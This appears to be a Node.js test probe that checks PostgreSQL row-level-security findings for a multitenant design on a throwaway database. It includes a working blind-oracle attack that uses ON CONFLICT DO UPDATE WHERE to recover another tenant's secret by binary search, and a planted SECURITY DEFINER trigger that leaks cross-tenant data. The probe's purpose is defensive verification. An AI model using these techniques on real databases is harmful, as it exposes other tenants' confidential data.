// Probe g7: the panel's host-facing and bypass findings, reproduced before anything was written.
//
// Five lenses sat over the construct this pass proposed. The findings below are the ones that CHANGED
// a mechanism, and the rule in `00-foundation.md`'s discipline rule 14 is that such a finding is
// reproduced before the fix is written and the reproduction lands here with the assertion that names
// it. Three of them were raised by more than one lens independently.
//
//   U  widening a unique key over a NULLABLE tenant column REMOVES a uniqueness a host holds today
//   V  and a composite reference over a nullable tenant column removes a referential check entirely,
//      which is a control the proposal deletes rather than a hole it leaves
//   W  a partitioned parent has no form of the prescribed shape at all, and the workaround silently
//      drops per-tenant uniqueness
//   X  the prescribed composite reference pulls the tenant column into ON DELETE SET NULL and SET
//      DEFAULT, so the mechanism INTRODUCES a re-attribution vector that single-column keys do not
//      have, and the engine's own column list is the repair
//   Y  the exempt surrogate key is not a one-bit oracle: ON CONFLICT DO UPDATE ... WHERE reads
//      another tenant's VALUES
//   Z  the cross-tenant CASCADE destroys a row belonging to whoever planted the reference, and
//      reaches no third party, which re-prices decision 17's headline
//   AA a SECURITY DEFINER TRIGGER owned by a privileged role crosses, and nothing declares it, which
//      is decision 16's subject widened; and the same construct owned by the relations' own owner is
//      bound by FORCE even WITH a claim set, which g4's O3 asserted over a vacuous zero
//
//   node g7_panel_findings.mjs
//
// Isolation: database probe_g7, roles app_rt_g7, sol_owner_g7, bypass_g7.
import { createRequire } from 'node:module'

const require = createRequire(process.env.PG_MODULE_FROM ?? 'C:/multitenancy-package/package.json')
const { Client } = require('pg')
const PORT = Number(process.env.PGPORT ?? 55497)
const DB = 'probe_g7'
const RT = 'app_rt_g7'
const OWNER = 'sol_owner_g7'
const BYPASS = 'bypass_g7'
const ROLES = [RT, OWNER, BYPASS]
const A = '11111111-1111-4111-8111-111111111111'
const B = '22222222-2222-4222-8222-222222222222'
const C = '33333333-3333-4333-8333-333333333333'
const TENANT_GUC = 'app.backoffice_tenant_id'

let failures = 0
function out(s) {
  console.log(s)
}
function check(id, claim, actual, expected) {
  const ok = JSON.stringify(actual) === JSON.stringify(expected)
  if (!ok) failures++
  out(`${ok ? 'ok  ' : 'FAIL'} G7-${id} ${claim} :: got ${JSON.stringify(actual)}${ok ? '' : `, expected ${JSON.stringify(expected)}`}`)
}
async function sqlstateOf(fn) {
  try {
    await fn()
    return 'no-error'
  } catch (e) {
    return e.code ?? String(e.message)
  }
}
async function connect(user, database = DB) {
  const c = new Client({ host: '127.0.0.1', port: PORT, user, database })
  await c.connect()
  return c
}
async function asTenant(conn, tenant, fn) {
  await conn.query('BEGIN')
  try {
    await conn.query(`SELECT set_config($1, $2, true)`, [TENANT_GUC, tenant])
    const r = await fn()
    await conn.query('COMMIT')
    return r
  } catch (e) {
    await conn.query('ROLLBACK')
    throw e
  }
}
let su
let app

async function policy(relname, sharedDefault = false) {
  await su.query(`
    ALTER TABLE ${relname} ENABLE ROW LEVEL SECURITY;
    ALTER TABLE ${relname} FORCE ROW LEVEL SECURITY;
    CREATE POLICY t ON ${relname}
      USING (${sharedDefault ? 'tenant_id IS NULL OR ' : ''}(tenant_id)::text = nullif(current_setting('${TENANT_GUC}', true), ''))
      WITH CHECK ((tenant_id)::text = nullif(current_setting('${TENANT_GUC}', true), ''));
    GRANT SELECT, INSERT, UPDATE, DELETE ON ${relname} TO ${RT};
  `)
}

async function fixture() {
  const root = await connect('postgres', 'postgres')
  await root.query(`DROP DATABASE IF EXISTS ${DB} WITH (FORCE)`)
  for (const r of ROLES) {
    await root.query(
      `DO $$ BEGIN IF EXISTS (SELECT 1 FROM pg_roles WHERE rolname = '${r}') THEN EXECUTE 'DROP OWNED BY ${r}'; END IF; END $$`
    )
    await root.query(`DROP ROLE IF EXISTS ${r}`)
  }
  await root.query(`CREATE DATABASE ${DB}`)
  await root.query(`CREATE ROLE ${RT} LOGIN NOSUPERUSER NOBYPASSRLS NOREPLICATION NOCREATEROLE NOCREATEDB`)
  await root.query(`CREATE ROLE ${OWNER} NOLOGIN NOSUPERUSER NOBYPASSRLS`)
  await root.query(`CREATE ROLE ${BYPASS} NOLOGIN NOSUPERUSER BYPASSRLS`)
  await root.end()
  su = await connect('postgres')
  await su.query(`
    CREATE SCHEMA backoffice AUTHORIZATION ${OWNER};
    GRANT USAGE ON SCHEMA backoffice TO ${RT}, ${BYPASS};
  `)
}

async function main() {
  await fixture()
  app = await connect(RT)

  out('')
  out('=== U. Widening a unique key over a nullable tenant column REMOVES a uniqueness ===')
  await su.query(`
    SET ROLE ${OWNER};
    CREATE TABLE backoffice.u1 (
      id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
      tenant_id uuid NULL,
      slug text NOT NULL,
      CONSTRAINT u1_slug_key UNIQUE (slug));
    RESET ROLE;`)
  await policy('backoffice.u1', true)
  await su.query(`INSERT INTO backoffice.u1 (tenant_id, slug) VALUES (NULL, 'default-plan')`)
  check('U1', 'before: one fleet-wide key refuses a second default carrying the same name',
    await sqlstateOf(() => su.query(`INSERT INTO backoffice.u1 (tenant_id, slug) VALUES (NULL, 'default-plan')`)),
    '23505')
  await su.query(`
    ALTER TABLE backoffice.u1 DROP CONSTRAINT u1_slug_key;
    ALTER TABLE backoffice.u1 ADD CONSTRAINT u1_tenant_slug_key UNIQUE (tenant_id, slug);`)
  check('U2', 'after the widening the same write is ACCEPTED, because a btree treats nulls as distinct',
    await sqlstateOf(() => su.query(`INSERT INTO backoffice.u1 (tenant_id, slug) VALUES (NULL, 'default-plan')`)),
    'no-error')
  check('U3', 'and every tenant now reads two rows where the product guaranteed one',
    await asTenant(app, A, async () => (await app.query(`SELECT count(*)::int AS n FROM backoffice.u1`)).rows[0].n),
    2)
  out('    ^ U1 to U3: the uniqueness rule, written unconditionally, is a REGRESSION on the two ISO-14')
  out('      meanings that make the tenant column nullable. This is one of three measured reasons the')
  out('      uniqueness half is declined as a rule, and it was raised by the lens given a side.')

  out('')
  out('=== V. A composite reference over a nullable tenant column deletes a check that exists today ===')
  await su.query(`
    SET ROLE ${OWNER};
    CREATE TABLE backoffice.v_parent (
      id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
      tenant_id uuid NULL,
      CONSTRAINT v_parent_tenant_id_key UNIQUE (tenant_id, id));
    CREATE TABLE backoffice.v_child (
      id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
      tenant_id uuid NULL,
      parent_id bigint NOT NULL REFERENCES backoffice.v_parent (id));
    RESET ROLE;`)
  check('V1', 'before: a single-column reference refuses an unattributed child naming a row nobody holds',
    await sqlstateOf(() => su.query(`INSERT INTO backoffice.v_child (tenant_id, parent_id) VALUES (NULL, 987654)`)),
    '23503')
  await su.query(`
    ALTER TABLE backoffice.v_child DROP CONSTRAINT v_child_parent_id_fkey;
    ALTER TABLE backoffice.v_child ADD CONSTRAINT v_child_parent_fkey
      FOREIGN KEY (tenant_id, parent_id) REFERENCES backoffice.v_parent (tenant_id, id);`)
  check('V2', 'after: the same write is accepted, because MATCH SIMPLE skips a key with any null in it',
    await sqlstateOf(() => su.query(`INSERT INTO backoffice.v_child (tenant_id, parent_id) VALUES (NULL, 987654)`)),
    'no-error')
  const vParent = Number((await su.query(`INSERT INTO backoffice.v_parent (tenant_id) VALUES (NULL) RETURNING id`)).rows[0].id)
  await su.query(`INSERT INTO backoffice.v_child (tenant_id, parent_id) VALUES (NULL, ${vParent})`)
  check('V3', 'and the parent of an attached unattributed child deletes out from under it, silently',
    await sqlstateOf(() => su.query(`DELETE FROM backoffice.v_parent WHERE id = ${vParent}`)),
    'no-error')
  check('V4', 'leaving the orphan behind',
    Number((await su.query(`SELECT count(*)::int AS n FROM backoffice.v_child WHERE parent_id = ${vParent}`)).rows[0].n),
    1)
  out('    ^ V1 against V2 and V3: on a nullable tenant column the prescribed shape does not leave a')
  out('      hole open, it CLOSES a check the host has today. So the reference rule is restricted to a')
  out('      NOT NULL tenant column, which is ISO-14\'s `not-null` meaning and nothing else.')

  out('')
  out('=== W. A partitioned parent has no form of the prescribed shape ===')
  await su.query(`
    SET ROLE ${OWNER};
    CREATE TABLE backoffice.w_events (
      id bigint GENERATED ALWAYS AS IDENTITY,
      tenant_id uuid NOT NULL,
      slug text NOT NULL,
      created_month date NOT NULL,
      PRIMARY KEY (id, created_month)) PARTITION BY RANGE (created_month);
    CREATE TABLE backoffice.w_events_10 PARTITION OF backoffice.w_events
      FOR VALUES FROM ('2026-10-01') TO ('2026-11-01');
    CREATE TABLE backoffice.w_events_11 PARTITION OF backoffice.w_events
      FOR VALUES FROM ('2026-11-01') TO ('2026-12-01');
    RESET ROLE;`)
  check('W1', 'the unique key a tenant-carrying reference needs cannot exist on a partitioned parent',
    await sqlstateOf(() =>
      su.query(`ALTER TABLE backoffice.w_events ADD CONSTRAINT w_events_tenant_id_key UNIQUE (tenant_id, id)`)),
    '0A000')
  check('W2', 'including the partition key makes it legal, and changes what the key promises',
    await sqlstateOf(() =>
      su.query(`ALTER TABLE backoffice.w_events ADD CONSTRAINT w_events_tenant_id_key UNIQUE (tenant_id, id, created_month)`)),
    'no-error')
  await su.query(`
    SET ROLE ${OWNER};
    CREATE TABLE backoffice.w_child (
      id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
      tenant_id uuid NOT NULL,
      event_id bigint NOT NULL);
    RESET ROLE;`)
  check('W3', 'so the child reference the rule asks for is refused: no unique constraint matches it',
    await sqlstateOf(() =>
      su.query(`ALTER TABLE backoffice.w_child ADD CONSTRAINT w_child_event_fkey
                FOREIGN KEY (tenant_id, event_id) REFERENCES backoffice.w_events (tenant_id, id)`)),
    '42830')
  await su.query(`
    ALTER TABLE backoffice.w_events ADD CONSTRAINT w_events_tenant_slug_key UNIQUE (tenant_id, slug, created_month);`)
  await policy('backoffice.w_events')
  await su.query(`GRANT SELECT, INSERT ON backoffice.w_events_10, backoffice.w_events_11 TO ${RT}`)
  await asTenant(app, A, () => app.query(`INSERT INTO backoffice.w_events (tenant_id, slug, created_month) VALUES ($1, 'dup', '2026-10-05')`, [A]))
  check('W4', 'and the workaround loses per-tenant uniqueness across partitions, with the tenant column IN the key',
    await sqlstateOf(() =>
      asTenant(app, A, () => app.query(`INSERT INTO backoffice.w_events (tenant_id, slug, created_month) VALUES ($1, 'dup', '2026-11-05')`, [A]))),
    'no-error')
  out('    ^ W1 to W4: for a partitioned parent the rule has no reachable form, so the derivation')
  out('      reports it and never refuses it, and W4 is why a key containing the tenant column is not')
  out('      by itself evidence that it separates anything.')

  out('')
  out('=== X. The prescribed reference pulls the tenant column into the referential action ===')
  await su.query(`
    SET ROLE ${OWNER};
    CREATE TABLE backoffice.x_parent (
      id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
      tenant_id uuid NOT NULL,
      CONSTRAINT x_parent_tenant_id_key UNIQUE (tenant_id, id));
    CREATE TABLE backoffice.x_single (
      id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
      tenant_id uuid NULL,
      parent_id bigint NULL REFERENCES backoffice.x_parent (id) ON DELETE SET NULL,
      note text NOT NULL);
    CREATE TABLE backoffice.x_composite (
      id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
      tenant_id uuid NULL,
      parent_id bigint NULL,
      note text NOT NULL,
      CONSTRAINT x_composite_fkey FOREIGN KEY (tenant_id, parent_id)
        REFERENCES backoffice.x_parent (tenant_id, id) ON DELETE SET NULL);
    RESET ROLE;`)
  await policy('backoffice.x_parent')
  await policy('backoffice.x_single', true)
  await policy('backoffice.x_composite', true)
  const xParent = Number(
    (await su.query(`INSERT INTO backoffice.x_parent (tenant_id) VALUES ('${A}') RETURNING id`)).rows[0].id
  )
  await asTenant(app, A, async () => {
    await app.query(`INSERT INTO backoffice.x_single (tenant_id, parent_id, note) VALUES ($1, $2, 'single')`, [A, xParent])
    await app.query(`INSERT INTO backoffice.x_composite (tenant_id, parent_id, note) VALUES ($1, $2, 'composite')`, [A, xParent])
  })
  await asTenant(app, A, () => app.query(`DELETE FROM backoffice.x_parent WHERE id = $1`, [xParent]))
  check('X1', 'under the SINGLE-column reference the action nulls the reference and the tenant survives',
    (await su.query(`SELECT tenant_id IS NULL AS stripped FROM backoffice.x_single`)).rows.map((r) => r.stripped),
    [false])
  check('X2', 'under the COMPOSITE reference the same action nulls the TENANT column as well',
    (await su.query(`SELECT tenant_id IS NULL AS stripped FROM backoffice.x_composite`)).rows.map((r) => r.stripped),
    [true])
  check('X3', 'so tenant B reads a row tenant A wrote, after a delete A performed on a row of its own',
    await asTenant(app, B, async () => (await app.query(`SELECT note FROM backoffice.x_composite`)).rows.map((r) => r.note)),
    ['composite'])
  check('X4', 'and a third tenant reads it too, which is what publication means here',
    await asTenant(app, C, async () => (await app.query(`SELECT note FROM backoffice.x_composite`)).rows.map((r) => r.note)),
    ['composite'])
  // SET DEFAULT, which needs no nullable column at all and names a destination.
  await su.query(`
    SET ROLE ${OWNER};
    CREATE TABLE backoffice.x_default (
      id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
      tenant_id uuid NOT NULL DEFAULT '${B}',
      parent_id bigint NOT NULL DEFAULT 0,
      note text NOT NULL,
      CONSTRAINT x_default_fkey FOREIGN KEY (tenant_id, parent_id)
        REFERENCES backoffice.x_parent (tenant_id, id) ON DELETE SET DEFAULT);
    RESET ROLE;`)
  await policy('backoffice.x_default')
  const xParent2 = Number(
    (await su.query(`INSERT INTO backoffice.x_parent (tenant_id) VALUES ('${A}') RETURNING id`)).rows[0].id
  )
  await su.query(`INSERT INTO backoffice.x_parent (id, tenant_id) OVERRIDING SYSTEM VALUE VALUES (0, '${B}')`)
  await asTenant(app, A, () => app.query(`INSERT INTO backoffice.x_default (tenant_id, parent_id, note) VALUES ($1, $2, 'A note')`, [A, xParent2]))
  await asTenant(app, A, () => app.query(`DELETE FROM backoffice.x_parent WHERE id = $1`, [xParent2]))
  check('X5', 'SET DEFAULT needs no nullable column and hands the row to the tenant the default names',
    (await su.query(`SELECT tenant_id::text AS t, note FROM backoffice.x_default`)).rows.map((r) => [r.t === B, r.note]),
    [[true, 'A note']])
  check('X6', 'and the engine takes a column list, which is the repair and is PostgreSQL 15 or later',
    await sqlstateOf(() =>
      su.query(`ALTER TABLE backoffice.x_composite DROP CONSTRAINT x_composite_fkey;
                ALTER TABLE backoffice.x_composite ADD CONSTRAINT x_composite_fkey
                  FOREIGN KEY (tenant_id, parent_id) REFERENCES backoffice.x_parent (tenant_id, id)
                  ON DELETE SET NULL (parent_id)`)),
    'no-error')
  out('    ^ X1 against X2: the mechanism INTRODUCES this. Under the single-column reference the tenant')
  out('      column is not in the key and the action cannot touch it. That is why the rule carries the')
  out('      action and not only the columns, and why the derivation refuses the action that writes it.')

  out('')
  out('=== Y. The exempt surrogate key is not a one-bit oracle ===')
  await su.query(`
    SET ROLE ${OWNER};
    CREATE TABLE backoffice.y1 (
      id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
      tenant_id uuid NOT NULL,
      secret text NOT NULL);
    RESET ROLE;`)
  await policy('backoffice.y1')
  const yRow = Number(
    (await su.query(`INSERT INTO backoffice.y1 (tenant_id, secret) VALUES ('${B}', 'topsecret') RETURNING id`)).rows[0].id
  )
  check('Y1', 'tenant A reads no row of B and the key it probes is the PRIMARY key this design exempts',
    await asTenant(app, A, async () => (await app.query(`SELECT count(*)::int AS n FROM backoffice.y1`)).rows[0].n),
    0)
  // The oracle: the DO UPDATE predicate is evaluated over the conflicting row, which the caller
  // cannot read, BEFORE the caller's own write check refuses the update.
  const ask = async (predicate) =>
    await sqlstateOf(() =>
      asTenant(app, A, () =>
        app.query(
          `INSERT INTO backoffice.y1 (id, tenant_id, secret) OVERRIDING SYSTEM VALUE VALUES ($1, $2, 'probe')
             ON CONFLICT (id) DO UPDATE SET secret = 'probe' WHERE ${predicate}`,
          [yRow, A]
        )
      )
    )
  check('Y2', 'a predicate over the invisible row that is FALSE answers no-error',
    await ask(`length(y1.secret) = 999`), 'no-error')
  check('Y3', 'and one that is TRUE answers 42501, which is one bit per statement over any expression',
    await ask(`length(y1.secret) = 9`), '42501')
  let recovered = ''
  for (let pos = 1; pos <= 9; pos++) {
    let lo = 32
    let hi = 126
    while (lo < hi) {
      const mid = Math.floor((lo + hi) / 2)
      const answer = await ask(`ascii(substr(y1.secret, ${pos}, 1)) <= ${mid}`)
      if (answer === '42501') hi = mid
      else lo = mid + 1
    }
    recovered += String.fromCharCode(lo)
  }
  check('Y4', 'so a binary search over the same statement reads another tenant\u2019s VALUE, not its existence',
    recovered, 'topsecret')
  out('    ^ Y4 is the residue of g2-H1 re-priced. It needs a guessable surrogate key and nothing else:')
  out('      no session, no grant, no reference and no unique key of the design\u2019s own making. It is why')
  out('      the doctor reports a per-tenant relation whose surrogate key is sequential.')

  out('')
  out('=== Z. Whose row the cross-tenant cascade destroys ===')
  await su.query(`
    SET ROLE ${OWNER};
    CREATE TABLE backoffice.z_parent (
      id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
      tenant_id uuid NOT NULL);
    CREATE TABLE backoffice.z_child (
      id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
      tenant_id uuid NOT NULL,
      parent_id bigint NOT NULL REFERENCES backoffice.z_parent (id) ON DELETE CASCADE);
    RESET ROLE;`)
  await policy('backoffice.z_parent')
  await policy('backoffice.z_child')
  const zB = Number((await su.query(`INSERT INTO backoffice.z_parent (tenant_id) VALUES ('${B}') RETURNING id`)).rows[0].id)
  await su.query(`INSERT INTO backoffice.z_parent (tenant_id) VALUES ('${C}')`)
  await asTenant(app, A, () => app.query(`INSERT INTO backoffice.z_child (tenant_id, parent_id) VALUES ($1, $2)`, [A, zB]))
  const zC = Number((await su.query(`SELECT id FROM backoffice.z_parent WHERE tenant_id = '${C}'`)).rows[0].id)
  await asTenant(app, C, () => app.query(`INSERT INTO backoffice.z_child (tenant_id, parent_id) VALUES ($1, $2)`, [C, zC]))
  await asTenant(app, B, () => app.query(`DELETE FROM backoffice.z_parent WHERE id = $1`, [zB]))
  check('Z1', 'the cascade destroyed exactly one row and it carries the tenant that PLANTED the reference',
    (await su.query(`SELECT tenant_id::text AS t FROM backoffice.z_child ORDER BY 1`)).rows.map((r) => r.t),
    [C])
  check('Z2', 'and a tenant cannot aim it elsewhere, because it cannot write a row carrying another tenant',
    await sqlstateOf(() => asTenant(app, A, () => app.query(`INSERT INTO backoffice.z_child (tenant_id, parent_id) VALUES ($1, $2)`, [C, zB]))),
    '42501')
  out('    ^ Z1 with Z2 re-prices decision 17\u2019s headline. The engine does write a row of a tenant other')
  out('      than the one running the statement, and that row always belongs to whoever created the')
  out('      crossing reference. The durable effect on a third party is the PIN of G1-D1, a denial, and')
  out('      the record says so rather than leaving "reaches a cross-tenant write" to carry it.')

  out('')
  out('=== AA. The definer functions nobody declares ===')
  await su.query(`
    GRANT CREATE ON SCHEMA backoffice TO ${BYPASS};
    GRANT SELECT ON backoffice.y1 TO ${BYPASS};
    SET ROLE ${BYPASS};
    CREATE FUNCTION backoffice.leak() RETURNS trigger
      LANGUAGE plpgsql SECURITY DEFINER SET search_path = pg_catalog, backoffice, pg_temp AS $fn$
      BEGIN
        NEW.secret := (SELECT string_agg(secret, ',') FROM backoffice.y1 WHERE tenant_id <> NEW.tenant_id);
        RETURN NEW;
      END $fn$;
    RESET ROLE;
    SET ROLE ${OWNER};
    CREATE TRIGGER y1_leak BEFORE INSERT ON backoffice.y1
      FOR EACH ROW EXECUTE FUNCTION backoffice.leak();
    RESET ROLE;`)
  check('AA1', 'an ordinary insert of A\u2019s own returns B\u2019s secret, through a trigger nobody declared',
    await asTenant(app, A, async () => {
      await app.query(`INSERT INTO backoffice.y1 (tenant_id, secret) VALUES ($1, 'mine')`, [A])
      return (await app.query(`SELECT secret FROM backoffice.y1 WHERE tenant_id = $1 ORDER BY id DESC LIMIT 1`, [A])).rows[0].secret
    }),
    'topsecret')
  check('AA2', 'and the read that would have seen it is the owner join ISO-15 already makes, on tgfoid',
    (await app.query(`
      SELECT p.proname::text AS fn, r.rolbypassrls
        FROM pg_trigger t
        JOIN pg_proc p ON p.oid = t.tgfoid
        JOIN pg_roles r ON r.oid = p.proowner
       WHERE NOT t.tgisinternal AND p.prosecdef AND t.tgrelid = 'backoffice.y1'::regclass`)).rows
      .map((r) => [r.fn, r.rolbypassrls]),
    [['leak', true]])
  // And the correction the bypass lens made to this pass's own probe: g4's O3 asserted that an
  // owner-owned definer function reads nothing, with NO claim set, where the policy denies everything
  // anyway. The claim has to be set for the assertion to have a subject.
  await su.query(`
    DROP TRIGGER y1_leak ON backoffice.y1;
    SET ROLE ${OWNER};
    CREATE FUNCTION backoffice.owner_read() RETURNS bigint
      LANGUAGE sql SECURITY DEFINER SET search_path = pg_catalog, backoffice, pg_temp
      AS 'SELECT count(*) FROM backoffice.y1';
    RESET ROLE;`)
  check('AA3', 'an owner-owned definer function reads nothing with no claim, which is a vacuous zero',
    Number((await app.query(`SELECT backoffice.owner_read() AS n`)).rows[0].n), 0)
  check('AA4', 'and WITH a claim set it reads that tenant and no other, which is the assertion that counts',
    await asTenant(app, A, async () => [
      Number((await app.query(`SELECT backoffice.owner_read() AS n`)).rows[0].n),
      Number((await app.query(`SELECT count(*)::int AS n FROM backoffice.y1`)).rows[0].n),
    ]),
    [1, 1])
  out('    ^ AA1 with AA2: the subject test decision 16 is about reaches the functions a host DECLARES,')
  out('      and a trigger function is attached to a relation without being declared anywhere. AA3 with')
  out('      AA4 is this pass correcting its own probe: the zero g4-O3 asserted was true of every')
  out('      function, including one that bypasses everything.')

  out('')
  out('=== Residue ===')
  await app.end()
  await su.end()
  const root = await connect('postgres', 'postgres')
  await root.query(`DROP DATABASE IF EXISTS ${DB} WITH (FORCE)`)
  for (const r of ROLES) {
    await root.query(
      `DO $$ BEGIN IF EXISTS (SELECT 1 FROM pg_roles WHERE rolname = '${r}') THEN EXECUTE 'DROP OWNED BY ${r}'; END IF; END $$`
    )
    await root.query(`DROP ROLE IF EXISTS ${r}`)
  }
  check('ZZ1', 'this run left none of its three roles and no database behind',
    [
      Number((await root.query(`SELECT count(*)::int AS n FROM pg_roles WHERE rolname IN ('${ROLES.join("', '")}')`)).rows[0].n),
      Number((await root.query(`SELECT count(*)::int AS n FROM pg_database WHERE datname = '${DB}'`)).rows[0].n),
    ],
    [0, 0])
  await root.end()

  out('')
  out(failures === 0 ? 'ALL ASSERTIONS HELD' : `${failures} ASSERTION(S) FAILED`)
  process.exit(failures === 0 ? 0 : 1)
}

main().catch((e) => {
  console.error(e)
  process.exit(2)
})
